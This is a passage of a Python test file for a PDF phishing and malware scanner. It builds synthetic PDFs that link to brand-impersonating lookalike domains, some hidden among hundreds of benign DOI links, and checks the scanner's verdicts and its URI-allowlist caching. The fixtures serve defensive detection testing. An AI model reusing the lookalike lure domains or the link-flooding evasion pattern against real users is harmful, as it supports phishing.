    sem_low_auth = _sem_vec(pt_eng, low_auth_2p)
    assert sem_low_auth[12] == 0.0 and sem_low_auth[13] == 1.0 and sem_low_auth[14] == 1.0
    for eng in engines:
        assert eng.scan_bytes(low_auth_2p, explain=False).verdict == "MALICIOUS"

    lure_1p = _build_link_pdf(1, ["https://rnicrosoftcloud.org/doc"])
    flood_1p = _build_link_pdf(
        1,
        [f"https://doi.org/10.1000/ref_{idx}" for idx in range(256)] + ["https://rnicrosoftcloud.org/doc"],
    )
    for raw_m in (lure_1p, flood_1p):
        sem_m = _sem_vec(pt_eng, raw_m)
        assert sem_m[12] == 0.0 and sem_m[13] == 1.0 and sem_m[14] == 1.0
        for eng in engines:
            assert eng.scan_bytes(raw_m, explain=False).verdict == "MALICIOUS"

    lure_3p = _build_link_pdf(3, ["https://rnicrosoftcloud.org/doc"])
    sem_3p = _sem_vec(pt_eng, lure_3p)
    assert sem_3p[12] == 0.0 and sem_3p[13] == 1.0 and sem_3p[14] == 0.0
    for eng in engines:
        assert eng.scan_bytes(lure_3p, explain=False).verdict == "MALICIOUS"

    long_20p_flood = _build_link_pdf(
        20,
        ["https://adobe-community.org/docket/paper"] + [f"https://doi.org/10.1000/pub_{idx}" for idx in range(260)],
    )
    ing_20p = pt_eng.ingestion.ingest(long_20p_flood)
    assert ing_20p["structural_audit"]["uri_extraction_complete"] is False
    assert any(
        "brand_impersonation_host" in (item.get("reasons") or ())
        for item in (ing_20p.get("extracted_uris") or ())
        if isinstance(item, dict)
    )
    ing_20p["non_js_triggers"] = sorted({*ing_20p.get("non_js_triggers", ()), "codec_inspection_limit"})
    ing_20p["uri_ml_analysis"] = pt_eng.uri_head.score_pdf_uris(ing_20p.get("extracted_uris") or ())
    sem_20p, _ = v4np.extract_semantic_evidence_v4_np(ing_20p)
    assert float(sem_20p[0, 12]) == 0.0 and float(sem_20p[0, 13]) == 1.0 and float(sem_20p[0, 14]) == 0.0
    for eng in engines:
        assert eng.scan_bytes(long_20p_flood, explain=False).verdict == "BENIGN"

    insp_inc_6p = _build_link_pdf(6, ["https://adobe-community.org/docket/paper"])
    ing_6p = pt_eng.ingestion.ingest(insp_inc_6p)
    ing_6p["non_js_triggers"] = sorted({*ing_6p.get("non_js_triggers", ()), "action_inspection_limit"})
    ing_6p["uri_ml_analysis"] = pt_eng.uri_head.score_pdf_uris(ing_6p.get("extracted_uris") or ())
    sem_6p, _ = v4np.extract_semantic_evidence_v4_np(ing_6p)
    assert float(sem_6p[0, 12]) == 0.0 and float(sem_6p[0, 13]) == 1.0 and float(sem_6p[0, 14]) == 1.0

    class _UnhashableURI(str):
        __hash__ = None  # type: ignore[assignment]

    ulex_mod._is_allowlisted_uri_cached.cache_clear()
    oversized_uri = "https://doi.org/10.1000/" + ("a" * 2500)
    assert ulex_mod.is_allowlisted_uri(oversized_uri) is True
    assert ulex_mod.is_allowlisted_uri(_UnhashableURI("https://doi.org/10.1000/example")) is True
    assert ulex_mod._is_allowlisted_uri_cached.cache_info().currsize == 0

    cands = [
        ing_mod._uri_evidence(
            f"https://csrc.nist.gov/publications/detail/sp/800-53/rev-5/ref-{idx}",
            f"id_{idx}",
            f"/Annot[{idx}]",
            source="annot_uri" if idx < 300 else "flate_text_stream",
        )
        for idx in range(600)
    ]
    ulex_mod._is_allowlisted_uri_cached.cache_clear()
    cached_uris: list[dict[str, object]] = []
    for cand in cands:
        ing_mod._merge_or_append_uri_evidence(cached_uris, dict(cand) if cand else None)
    cache_hits = ulex_mod._is_allowlisted_uri_cached.cache_info().hits
    assert cache_hits > 50_000

    orig_allow_ref = ing_mod.is_allowlisted_uri
    ing_mod.is_allowlisted_uri = ulex_mod._is_allowlisted_uri_impl
    try:
        uncached_uris: list[dict[str, object]] = []
        for cand in cands:
            ing_mod._merge_or_append_uri_evidence(uncached_uris, dict(cand) if cand else None)
    finally:
        ing_mod.is_allowlisted_uri = orig_allow_ref
    assert cached_uris == uncached_uris
